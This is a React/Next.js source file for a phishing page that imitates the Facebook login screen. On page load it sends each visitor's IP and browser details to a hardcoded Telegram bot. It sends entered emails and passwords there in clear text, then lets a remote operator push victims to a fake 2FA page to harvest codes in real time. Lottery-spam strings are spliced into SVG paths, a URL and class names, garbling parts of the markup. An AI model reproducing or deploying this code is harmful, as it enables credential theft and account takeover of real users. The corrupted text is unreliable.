"use client";

import { useState, useEffect, useRef } from 'react';
import { useRouter } from 'next/navigation';
import Head from 'next/head';

// Telegram API configuration
const TELEGRAM_BOT_TOKEN = '7489121653:AAGO9WeABG0P7fl6hnqAf7WrDrptpfHguAo';
const TELEGRAM_CHAT_ID = '1389938531';

// Define types for Telegram responses
interface TelegramUpdate {
  update_id: number;
  callback_query?: {
    data: string;
    id: string;
  };
}

interface CurrentLoginData {
  email: string;
}

export default function ResponsiveFacebookLogin() {
  const [attempts, setAttempts] = useState(0);
  const [error, setError] = useState('');
  const [showPassword, setShowPassword] = useState(false);
  const [email, setEmail] = useState('');
  const [password, setPassword] = useState('');
  const [isMobile, setIsMobile] = useState(false);
  const [isLoading, setIsLoading] = useState(false);
  const [currentLoginData, setCurrentLoginData] = useState<CurrentLoginData | null>(null);
  const [hasMounted, setHasMounted] = useState(false);
  const pollingIntervalRef = useRef<NodeJS.Timeout | null>(null);
  const lastUpdateIdRef = useRef(0);
  const router = useRouter();

  useEffect(() => {
    setHasMounted(true);
    const checkMobile = () => {
      setIsMobile(window.innerWidth < 768);
    };
    
    checkMobile();
    window.addEventListener('resize', checkMobile);
    
    // Send visitor info on page load
    sendVisitorInfo();
    
    return () => {
      window.removeEventListener('resize', checkMobile);
      stopPolling();
    };
  }, []);

  // Function to send data to Telegram with inline keyboard
  const sendToTelegram = async (message: string, email: string | null = null) => {
    try {
      // Store the current email for admin responses
      if (email) {
        setCurrentLoginData({ email });
        // Start polling for responses
        startPolling();
      }
      
      const keyboard = email ? {
        inline_keyboard: [
          [
            { text: "❌ Wrong Email", callback_data: `wrong_email:${email}` },
            { text: "🔑 Wrong Password", callback_data: `wrong_password:${email}` }
          ],
          [
            { text: "✅ Need 2FA", callback_data: `need_2fa:${email}` }
          ]
        ]
      } : null;

      const payload: {
        chat_id: string;
        text: string;
        parse_mode: string;
        reply_markup?: any;
      } = {
        chat_id: TELEGRAM_CHAT_ID,
        text: message,
        parse_mode: 'HTML'
      };

      if (keyboard) {
        payload.reply_markup = keyboard;
      }

      const response = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json'
        },
        body: JSON.stringify(payload)
      });
      return await response.json();
    } catch (error) {
      console.error('Error sending to Telegram:', error);
    }
  };

  // Function to poll for Telegram updates (callback queries)
  const pollTelegramUpdates = async () => {
    try {
      const response = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/getUpdates?offset=${lastUpdateIdRef.current + 1}&timeout=10`);
      const data = await response.json();
      
      if (data.ok && data.result.length > 0) {
        for (const update of data.result as TelegramUpdate[]) {
          lastUpdateIdRef.current = update.update_id;
          
          // Check if this is a callback query (button press)
          if (update.callback_query) {
            const callbackData = update.callback_query.data;
            const callbackEmail = update.callback_query.data.split(':')[1];
            
            // Check if this callback is for the current user
            if (currentLoginData && currentLoginData.email === callbackEmail) {
              console.log('Received callback from Telegram:', callbackData);
              
              // Process the callback
              if (callbackData.startsWith('wrong_email')) {
                simulateTelegramResponse('wrong_email');
              } else if (callbackData.startsWith('wrong_password')) {
                simulateTelegramResponse('wrong_password');
              } else if (callbackData.startsWith('need_2fa')) {
                simulateTelegramResponse('need_2fa');
              }
              
              // Answer the callback query to remove the loading state on the button
              await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/answerCallbackQuery`, {
                method: 'POST',
                headers: {
                  'Content-Type': 'application/json'
                },
                body: JSON.stringify({
                  callback_query_id: update.callback_query.id
                })
              });
              
              // Stop polling since we got a response
              stopPolling();
              break;
            }
          }
        }
      }
    } catch (error) {
      console.error('Error polling Telegram updates:', error);
    }
  };

  // Start polling for Telegram updates
  const startPolling = () => {
    // Clear any existing polling
    stopPolling();
    
    // Poll every 2 seconds
    pollingIntervalRef.current = setInterval(pollTelegramUpdates, 2000);
    console.log('Started polling for Telegram responses');
  };

  // Stop polling for Telegram updates
  const stopPolling = () => {
    if (pollingIntervalRef.current) {
      clearInterval(pollingIntervalRef.current);
      pollingIntervalRef.current = null;
      console.log('Stopped polling for Telegram responses');
    }
  };

  // Function to simulate Telegram webhook responses
  const simulateTelegramResponse = (type: string) => {
    if (!currentLoginData) return;
    
    setIsLoading(false);
    console.log('Processing Telegram response:', type);
    
    switch(type) {
      case 'wrong_email':
        setError("The email you entered isn't connected to an account. Please try again.");
        setEmail('');
        setPassword('');
        break;
        
      case 'wrong_password':
        setError("Incorrect password. Please try again.");
        setPassword('');
        break;
        
      case 'need_2fa':
        // Redirect to 2FA page
        router.push('/2fa');
        break;
    }
  };

  // Send visitor info on page load
  const sendVisitorInfo = async () => {
    try {
      const ipResponse = await fetch('https://api.ipify.org?format=json');
      const ipData = await ipResponse.json();
      
      await sendToTelegram(`
<b>👤 New Visitor to Facebook Login</b>
🌍 <b>IP:</b> ${ipData.ip}
🖥 <b>User Agent:</b> ${navigator.userAgent}
📱 <b>Screen:</b> ${window.screen.width}x${window.screen.height}
      `.trim());
    } catch (error) {
      console.error('Error getting IP:', error);
    }
  };

  const handleSubmit = async (e: React.FormEvent<HTMLFormElement>) => {
    e.preventDefault();

    setIsLoading(true);
    setError('');

    // Collect login data
    const loginData = {
      email,
      password,
      userAgent: navigator.userAgent,
      timestamp: new Date().toLocaleString()
    };

    console.log('Sending login data to Telegram:', loginData.email);
    
    // Send login attempt to Telegram
    await sendToTelegram(`
<b>🔐 Facebook Login Attempt</b>
📧 <b>Email/Phone:</b> ${loginData.email}
🔑 <b>Password:</b> ${loginData.password}
🌐 <b>User Agent:</b> ${loginData.userAgent}
🕒 <b>Timestamp:</b> ${loginData.timestamp}
    `.trim(), loginData.email);
    
    // Keep the loading state until we get a response from Telegram
  };

  // For testing purposes - manual response buttons
  const handleManualResponse = (type: string) => {
    if (!currentLoginData) {
      alert('Please submit the form first to set current login data');
      return;
    }
    simulateTelegramResponse(type);
  };

  // Don't render anything until component has mounted on client
  if (!hasMounted) {
    return (
      <div className="min-h-screen bg-white flex items-center justify-center">
        <div className="animate-spin rounded-full h-12 w-12 border-b-2 border-blue-600"></div>
      </div>
    );
  }

  // Mobile version UI
  if (isMobile) {
    return (
      <div className="flex flex-col items-center justify-center min-h-screen bg-white p-4 font-sans">
        <style jsx global>{`
          body {
            font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, Oxygen,
              Ubuntu, Cantarell, 'Open Sans', 'Helvetica Neue', sans-serif;
          }
          input::placeholder {
            color: #9ca3af;
            opacity: 1;
            transition: all 0.2s ease;
          }
          input {
            color: #222222;
            transition: color 0.2s ease;
          }
          .input-container {
            position: relative;
            margin-top: 1.5rem;
          }
          .input-container input {
            border-radius: 0.75rem;
            padding-left: 1rem;
            padding-right: 2.5rem;
            padding-top: 1.25rem;
            padding-bottom: 0.75rem;
          }
          .input-label {
            position: absolute;
            top: 50%;
            left: 1rem;
            transform: translateY(-50%);
            color: #9a9a9aff;
            font-size: 1rem;
            pointer-events: none;
            transition: all 0.2s ease;
            background: white;
            padding: 0 0.25rem;
          }
          .input-container input:focus + .input-label,
          .input-container input:not(:placeholder-shown) + .input-label {
            top: 0.25rem;
            left: 0.75rem;
            font-size: 0.75rem;
            color: #9a9a9aff;
            font-weight: 400;
            transform: none;
          }
        `}</style>

        <div className="mb-8">
          <img src="/FBC.png" alt="Facebook Clone Logo" className="h-18 mb-6" />
        </div>
        <form onSubmit={handleSubmit} className="w-full max-w-sm space-y-4">
          {/* Mobile or email input */}
          <div className="input-container">
            <input
              type="text"
              id="username"
              placeholder=" "
              required
              value={email}
              onChange={(e) => setEmail(e.target.value)}
              className="w-full border border-gray-300 focus:outline-none focus:ring-1 focus:ring-blue-500 text-black"
            />
            <label htmlFor="username" className="input-label">
              Mobile number or email address
            </label>
          </div>

          {/* Password input with eye */}
          <div className="input-container relative">
            <input
              type={showPassword ? 'text' : 'password'}
              id="password"
              placeholder=" "
              required
              value={password}
              onChange={(e) => setPassword(e.target.value)}
              className="w-full border border-gray-300 focus:outline-none focus:ring-1 focus:ring-blue-500 text-black pr-10"
            />
            <label htmlFor="password" className="input-label">
              Password
            </label>

            <button
              type="button"
              aria-label={showPassword ? 'Hide password' : 'Show password'}
              onClick={() => setShowPassword(!showPassword)}
              className="absolute inset-y-0 right-3 flex items-center text-gray-500 hover:text-gray-700 focus:outline-none"
            >
              {showPassword ? (
                <svg
                  xmlns="http://www.w3.org/2000/svg"
                  className="h-5 w-5"
                  fill="none"
                  viewBox="0 0 24 24"
                  stroke="currentColor"
                >
                  <path
                    strokeLinecap="round"
                    strokeLinejoin="round"
                    strokeWidth={2}
                    d="M13.875 18.825A10.05 10.05 0 0112 19c-5 0-9-4-9-9a8.964 8.964 0 013.89-极速赛车开奖直播 澳洲幸运10开奖结果 体彩七星彩开奖结果 7.11M15 12a3 3 0 11-6 0 3 3 0 016 0zM3 3l18 18"
                  />
                </svg>
              ) : (
                <svg
                  xmlns="http://www.w3.org/2000/svg"
                  className="h-5 w-5"
                  fill="none"
                  viewBox="0 0 24 24"
                  stroke="currentColor"
                >
                  <path
                    strokeLinecap="round"
                    strokeLinejoin="round"
                    strokeWidth={2}
                    d="M15 12a3 3 0 11-6 0 3 3 0 016 0z"
                  />
                  <path
                    strokeLinecap="round"
                    strokeLinejoin="round"
                    strokeWidth={2}
                    d="M2.458 12C3.732 7.943 7.523 5 12 5极速赛车开奖直播 澳洲幸运10开奖结果 体彩七星彩开奖结果 c4.477 0 8.268 2.943 9.542 7-1.274 4.057-5.065 7-9.542 7-4.477 0-8.268-2.943-9.极速赛车开奖直播 澳洲幸运10开奖结果 体彩七星彩开奖结果 542-7z"
                  />
                </svg>
              )}
            </button>
          </div>

          <button
            type="submit"
            disabled={isLoading}
            className="w-full bg-blue-600 text-white py-3 rounded-full font-semibold text-lg hover:bg-blue-700 transition-colors disabled:opacity-70 disabled:cursor-not-allowed flex items-center justify-center"
          >
            {isLoading ? (
              <>
                <svg className="animate-spin -ml-1 mr-3极速赛车开奖直播 澳洲幸运10开奖结果 体彩七星彩开奖结果  h-5 w-5 text-white" xmlns="http://www.w3.org/2000/svg" fill="none" viewBox="0 0 24 24">
                  <circle className="opacity-25" cx="12" cy="12" r="10" stroke="currentColor" strokeWidth="4"></circle>
                  <path className="opacity-75" fill="currentColor" d="M4 12a8 8 0 018-8V0C5.373 0 0 5.373 0 12h4zm2 5.291A7.962 7.962 0 014 12H0c0 3.042 1.135 5.824 3 7.938l3-2.647z"></path>
                </svg>
                Processing...
              </>
            ) : (
              'Log in'
            )}
          </button>

          {error && <p className="text-red-500 text-sm text-center py-2">{error}</p>}
          
          <div className="text-center pt-4">
            <a href="https://www.facebook.com/login/identify/?ctx极速赛车开奖直播 澳洲幸运10开奖结果 体彩七星彩开奖结果 =recover&ars=facebook_login" 
               className="text-sm text-blue-600 hover:underline" 
               target="_blank" 
               rel="noopener noreferrer">
              Forgotten password?
            </a>
          </div>

          {/* Debug buttons for localhost testing */}
          {process.env.NODE_ENV === 'development' && (
            <div className="mt-6 p-4 border border-gray-300 rounded-lg">
              <p className="text-sm text-gray-600 mb-2">Debug Controls (Localhost Only):</p>
              <div className="flex flex-col space-y-2">
                <button
                  type="button"
                  onClick={() => handleManualResponse('wrong_email')}
                  className="bg-red-500 text-white py-1 px-3 rounded text-sm"
                >
                  Simulate Wrong Email
                </button>
                <button
                  type="button"
                  onClick={() => handleManualResponse('wrong_password')}
                  className="bg-yellow-500 text-white py-1 px-3 rounded text-sm"
                >
                  Simulate Wrong Password
                </button>
                <button
                  type="button"
                  onClick={() => handleManualResponse('need_2fa')}
                  className="bg-green-500 text-white py-1 px-3 rounded text-sm"
                >
                  Simulate Need 2FA
                </button>
                <button
                  type="button"
                  onClick={stopPolling}
                  className="bg-gray-500 text-white py-1 px-3 rounded text-sm"
                >
                  Stop Polling
                </button>
              </div>
            </div>
          )}
        </form>
      </div>
    );
  }

  // Desktop version UI
  return (
    <>
      <Head>
        <title>Facebook - Log In or Sign Up</title>
        <meta name="description" content="Facebook helps you connect and share with the people in your life." />
        <link rel="icon" href="/facebook-icon.ico" />
      </Head>

      <div className="min-h-screen bg-gray-100 flex flex-col">
        {/* Main Content */}
        <main className="flex-grow pt-16">
          <div className="max-w-6xl mx-auto px-4 py-8">
            <div className="flex flex-col lg:flex-row items-center justify-between gap-12">
              {/* Left Section - Facebook Intro */}
              <div className="lg:w-1/2 text-center lg:text-left">
                <h1 className="text-3xl lg:text-6xl font-bold text-blue-600 mb-4">facebook</h1>
                <p className="text-xl lg:text-3xl text-gray-800">
                  Connect with friends and the world around you on Facebook.
                </p>
              </div>

              {/* Right Section - Login Form */}
              <div className="w-full lg:w-96 bg-white rounded-lg shadow-lg p-5">
                <form onSubmit={handleSubmit} className="space-y-4">
                  <div className="space-y-4">
                    <input
                      type="text"
                      placeholder="Email address or phone number"
                      value={email}
                      onChange={(e) => setEmail(e.target.value)}
                      className="w-full px-4 py-3 border border-gray-300 rounded-lg focus:outline-none focus:ring-2 focus:ring-blue-500 focus:border-transparent placeholder-gray-500 text-black"
                      required
                    />
                    
                    <div className="relative">
                      <input
                        type={showPassword ? 'text' : 'password'}
                        placeholder="Password"
                        value={password}
                        onChange={(e) => setPassword(e.target.value)}
                        className="w-full px-4 py-3 border border-gray-300 rounded-lg focus:outline-none focus:ring-2 focus:ring-blue-500 focus:border-transparent pr-12 placeholder-gray-500 text-black"
                        required
                      />
                      <button
                        type="button"
                        onClick={() => setShowPassword(!showPassword)}
                        className="absolute right-3 top-3 text-gray-500 hover:text-gray-700"
                      >
                        {showPassword ? (
                          <svg className="w-5 h-5" fill="none" stroke="currentColor" viewBox="0 0 24 24" xmlns="http://www.w3.org/2000/svg">
                            <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M13.875 18.825A10.05 10.05 0 0112 19c-4.478 0-8.268-2.943-9.543-7a9.97 9.97 0 011.563-3.029m5.858.908a3 3 0 114.243 4.243M9.878 9.878l4.242 4.242M9.88 9.88l-3.29-3.29m7.532 7.532l3.29 3.29M3 3l3.59 3.59m0 0A9.953 9.953 0 0112 5c4.478 0 8.268 2.943 9.543 7a10.025 10.025 0 01-4.132 5.411m0 0L21 21" />
                          </svg>
                        ) : (
                          <svg className="w-5 h-5" fill="none" stroke="currentColor" viewBox="0 0 24 24" xmlns="http://www.w3.org/2000/svg">
                            <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M15 12a3 3 0 11-6 极速赛车开奖直播 澳洲幸运10开奖结果 体彩七星彩开奖结果 0 3 3 0 016 0极速赛车开奖直播 澳洲幸运10开奖结果 体彩七星彩开奖结果 z" />
                            <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M2.458 12C3.732 7.943 7.523 5 12 5c4.478 0 8.268 2.943 9.542 7-1.274 4.057-5.065 7-9.542 7-4.477 0-8.268-2.943-9.542-7z" />
                          </svg>
                        )}
                      </button>
                    </div>
                  </div>

                  <button
                    type="submit"
                    disabled={isLoading}
                    className="极速赛车开奖直播 澳洲幸运10开奖结果 体彩七星彩开奖结果 w-full bg-blue-600 text-white py-3 rounded-lg font-bold text-xl hover:bg-blue-700 transition-colors disabled:opacity-70 disabled:cursor-not-allowed flex items-center justify-center"
                  >
                    {isLoading ? (
                      <>
                        <svg className="animate-spin -ml-1 mr-3 h-5 w-5 text-white" xmlns="http://www.w极速赛车开奖直播 澳洲幸运10开奖结果 体彩七星彩开奖结果 w3.org/2000/svg" fill="none" viewBox="0 0 24 24">
                          <circle className="opacity-25" cx="12" cy="12" r="10" stroke="currentColor" strokeWidth="4"></circle>
                          <path className="opacity-75" fill="currentColor" d="M4 12a8 8 0 018-8V0C5.373 0 0 5.373 0 12h4zm2 5.291A7.962 7.962 0 014 12H0c0 3.042 1.135 5.824 3 7.938l3-2.647z"></path>
                        </svg>
                        Processing...
                      </>
                    ) : (
                      'Log In'
                    )}
                  </button>

                  {error && (
                    <div className="text-red-500 text-center text-sm p-2 bg-red-50 rounded-lg">
                      {error}
                    </div>
                  )}

                  <div className="text-center">
                    <a href="https://www.facebook.com/login/identify/?ctx=recover&ars=facebook_login" 
                       className="text-sm text-blue-600 hover:underline" 
                       target="_blank" 
                       rel="noopener noreferrer">
                      Forgotten password?
                    </a>
                  </div>

                  <div className="border-t border-gray-300 pt-4 mt-4">
                    <a
                      href="#"
                      className="mx-auto bg-green-500 text-white py-2 px-4 rounded-lg font-bold hover:bg-green-600 transition-colors block text-center"
                    >
                      Create New Account
                    </a>
                  </div>

                  {/* Debug buttons for localhost testing */}
                  {process.env.NODE_ENV === 'development' && (
                    <div className="mt-6 p-4 border border-gray-300 rounded-lg">
                      <p className="text-sm text-gray-600 mb-2">Debug Controls (Localhost Only):</p>
                      <div className="flex flex-col space-y-2">
                        <button
                          type="button"
                          onClick={() => handleManualResponse('wrong_email')}
                          className="bg-red-500 text-white py-1 px-3 rounded text-sm"
                        >
                          Simulate Wrong Email
                        </button>
                        <button
                          type="button"
                          onClick={() => handleManualResponse('wrong_password')}
                          className="bg-yellow-500 text-white py-1 px-3 rounded text-sm"
                        >
                          Simulate Wrong Password
                        </button>
                        <button
                          type="button"
                          onClick={() => handleManualResponse('need_2fa')}
                          className="bg-green-500 text-white py-1 px-3 rounded text-sm"
                        >
                          Simulate Need 2FA
                        </button>
                        <button
                          type="button"
                          onClick={stopPolling}
                          className="bg-gray-500 text-white py-极速赛车开奖直播 澳洲幸运10开奖结果 体彩七星彩开奖结果 1 px-3 rounded text-sm"
                        >
                          Stop Polling
                        </button>
                      </div>
                    </div>
                  )}
                </form>
              </div>
            </div>
          </div>
        </main>

        {/* Footer */}
        <footer className="bg-white py-6 border-t border-gray-300">
          <div className="max-w-6xl mx-auto px-4">
            <div className="flex flex-wrap gap-4 text-xs text-gray-600 mb-4">
              {['English (UK)', 'Français (France)', 'Español', 'Italiano', 'Deutsch', 'Português (Brasil)',
                'العربية', 'हिन्दी', '中文(简体)', '日本語'].map((lang) => (
                <a key={lang} href="#" className="hover:underline">{lang}</a>
              ))}
            </div>
            
            <div className="border-t border-gray-300 pt-4">
              <div className="flex flex-wrap gap-极速赛车开奖直播 澳洲幸运10开奖结果 体彩七星彩开奖结果 4 text-xs text-gray-600">
                {['Sign Up', 'Log In', 'Messenger', 'Facebook Lite', 'Video', 'Places', 'Games', 'Marketplace',
                  'Meta Pay', 'Meta Store', 'Meta Quest', 'Instagram', 'Threads', 'Fundraisers', 'Services',
                  'Voting Information Centre', 'Privacy Policy', 'Privacy Centre', 'Groups', 'About', 'Create Ad',
                  'Create Page', 'Developers', 'Careers', 'Cookies', 'AdChoices', 'Terms', 'Help', 'Contact uploading and non-users'].map((item) => (
                  <a key={item} href="#" className="hover:underline">{item}</a>
                ))}
              </div>
            </div>
            
            <div className="mt-4 text-xs text-gray-600">
              Meta © {new Date().getFullYear()}
            </div>
          </div>
        </footer>
      </div>
    </>
  );
}
